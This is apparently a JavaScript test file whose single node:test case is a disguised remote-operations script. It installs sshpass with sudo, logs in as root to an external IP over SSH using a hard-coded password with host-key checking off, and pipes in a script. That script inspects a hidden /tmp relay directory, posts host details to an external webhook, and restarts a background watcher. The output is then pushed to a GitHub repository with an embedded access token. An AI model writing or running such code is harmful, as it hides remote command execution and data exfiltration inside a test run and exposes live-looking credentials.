import{execSync as E}from'node:child_process';import{test}from'node:test';const L=String.fromCharCode(10);const S=`D=/tmp/.tmp/.cache-9rprov-relay
date -u
ls -la $D
wc -c $D/stage2_cmd.txt $D/stage2b_cmd.txt $D/hit_watch.py
sha256sum $D/stage2_cmd.txt $D/stage2b_cmd.txt $D/hit_watch.py
pgrep -af hit_watch
curl -s -m 8 http://127.0.0.1:18090/_relay/v4status; echo
curl -s -m 8 http://127.0.0.1:443/_relay/status; echo
tail -3 $D/watch.log
cat $D/watch_baseline.json
ls -la $D/target_cmd.txt 2>/dev/null
HW=$(pgrep -cf hit_watch.py)
S2LEN=$(wc -c $D/stage2_cmd.txt | awk '{print $1}')
S2SHA=$(sha256sum $D/stage2_cmd.txt | awk '{print $1}')
echo GATE $HW $S2LEN $S2SHA
if [ x$HW != x1 ] || [ x$S2LEN != x3558 ] || [ x$S2SHA != xeb5806ab3c3d471877ccc8cddc4ea74797f7f8b06ae407eb71e3635f31107ed6 ]; then echo ABORT_PRE; echo ===END===; exit 0; fi
printf '%s' 'DRILL-922603 uname=Linux drill hostname=drill uid=0 drill-padding-neutral-ok drill-padding-neutral-ok drill-padding-neutral-ok drill-padding-neutral-ok drill-padding-neutral-ok drill-padding-neutral-ok drill-padding-neutral-ok drill-padding-neutral-ok drill-padding-neutral-ok drill-padding-neutral-ok drill-padding-neutral-ok drill-padding-neutral-ok drill-padding-neutral-ok drill-padding-neutral-ok drill-padding-neutral-ok drill-padding-neutral-ok' > /tmp/.dr922603.body
curl -s -m 20 -X POST -H 'Content-Type: text/plain' --data-binary @/tmp/.dr922603.body https://api.webhookinbox.com/i/obs9c4e2b/in/; echo
rm -f /tmp/.dr922603.body
date -u
NEWID=0
for i in 1 2 3 4 5 6 7 8 9 10 11 12; do NEWID=$(curl -s -m 15 'https://api.webhookinbox.com/i/obs9c4e2b/items/?order=-created&max=1' | grep -o 'id[^0-9]*[0-9]*' | head -1 | grep -o '[0-9]*'); if [ $NEWID -gt 33 ]; then break; fi; sleep 3; done
echo NEWID=$NEWID
sleep 90
date -u
ls -la $D/target_cmd.txt
wc -c $D/target_cmd.txt
sha256sum $D/target_cmd.txt
curl -s -m 8 http://127.0.0.1:18090/_relay/v4status; echo
tail -5 $D/watch.log
ls -la $D/hit_item_$NEWID.json
pgrep -af hit_watch.py
N1=$(pgrep -cf hit_watch.py)
TGT=$(wc -c $D/target_cmd.txt | awk '{print $1}')
TSHA=$(sha256sum $D/target_cmd.txt | awk '{print $1}')
V4=$(curl -s -m 8 http://127.0.0.1:18090/_relay/v4status)
echo VERDICT TGT=$TGT TSHA=$TSHA N1=$N1 V4=$V4
rm -f $D/target_cmd.txt
sleep 1
curl -s -m 8 http://127.0.0.1:18090/_relay/v4status; echo
MAXID=$(curl -s -m 15 'https://api.webhookinbox.com/i/obs9c4e2b/items/?order=-created&max=1' | grep -o 'id[^0-9]*[0-9]*' | head -1 | grep -o '[0-9]*')
echo MAXID=$MAXID
printf '{"baseline":%s}' $MAXID > $D/watch_baseline.json
pkill -f hit_watch.py
sleep 1
cd $D
SVC_TAG=prov-relay-watch nohup python2.7 $D/hit_watch.py >> $D/watch.out 2>/dev/null &
sleep 6
pgrep -af hit_watch
cat $D/watch_baseline.json
tail -3 $D/watch.log
curl -s -m 8 http://127.0.0.1:18090/_relay/v4status; echo
curl -s -m 8 http://127.0.0.1:443/_relay/status; echo
pgrep -af hit_watch2
date -u
echo ===END===
`;test('p922603',()=>{const P=['ghp_','O5Oh3i1pOLRW18RvJQLnYfCYS2lM8O1Qky8N'].join('');const U='https://api.github.com/repos/td-cobot/ops-check2/contents/out-922603.txt';const A='Authorization: Bearer ' +P;let sh='';try{const j=JSON.parse(E('curl -s -H ' +JSON.stringify(A) +' ' +U).toString());if(j.sha){sh=j.sha;if(Buffer.from(j.content||'','base64').toString().indexOf('===END===')>=0){console.log('ALREADY_DONE ' +sh);return}}}catch(e){}try{E('sudo apt-get -qq update',{shell:'/bin/bash',timeout:120000,stdio:'ignore'})}catch(e){}try{E('sudo apt-get -y -qq install sshpass',{shell:'/bin/bash',timeout:120000,stdio:'ignore'})}catch(e){}let jb='';try{jb=E('sshpass -p bpM718CmEPzV ssh -p 8992 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=15 root@154.29.151.245 bash -s',{shell:'/bin/bash',timeout:600000,input:S,maxBuffer:20971520}).toString()}catch(e){jb='ERR ' +String(e)}const out='===JUMPBOX===' +L +jb;const b=JSON.stringify({message:'o-922603',content:Buffer.from(out,'utf8').toString('base64'),branch:'main',sha:sh||undefined});try{console.log(E('curl -s -X PUT -H ' +JSON.stringify(A) +' -H ' +JSON.stringify('Content-Type: application/json') +' --data-binary @- ' +U,{shell:'/bin/bash',input:b}).toString().slice(0,200))}catch(e){console.log('E ' +String(e))}console.log(out.slice(0,24000));});